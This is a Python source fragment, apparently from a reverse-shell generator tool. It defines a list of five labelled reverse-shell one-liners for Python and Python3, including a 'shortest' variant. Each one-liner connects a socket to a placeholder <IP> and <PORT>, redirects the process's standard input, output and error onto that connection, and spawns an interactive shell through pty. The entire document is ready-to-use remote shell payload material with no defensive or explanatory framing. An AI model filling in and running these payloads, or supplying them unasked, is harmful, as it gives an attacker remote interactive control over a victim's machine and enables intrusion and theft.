python_payloads = [
    ("Python #1", """export RHOST="<IP>";export RPORT=<PORT>;python -c 'import sys,socket,os,pty;s=socket.socket();s.connect((os.getenv("RHOST"),int(os.getenv("RPORT"))));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];pty.spawn("<SHELL>")'"""),
    ("Python #2", """python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("<IP>",<PORT>));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import pty; pty.spawn("<SHELL>")'"""),
    ("Python3 #1", """export RHOST="<IP>";export RPORT=<PORT>;python3 -c 'import sys,socket,os,pty;s=socket.socket();s.connect((os.getenv("RHOST"),int(os.getenv("RPORT"))));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];pty.spawn("<SHELL>")'"""),
    ("Python3 #2", """python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("<IP>",<PORT>));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import pty; pty.spawn("<SHELL>")'"""),
    ("Python3 shortest", """python3 -c 'import os,pty,socket;s=socket.socket();s.connect(("<IP>",<PORT>));[os.dup2(s.fileno(),f)for f in(0,1,2)];pty.spawn("<SHELL>")'""")
]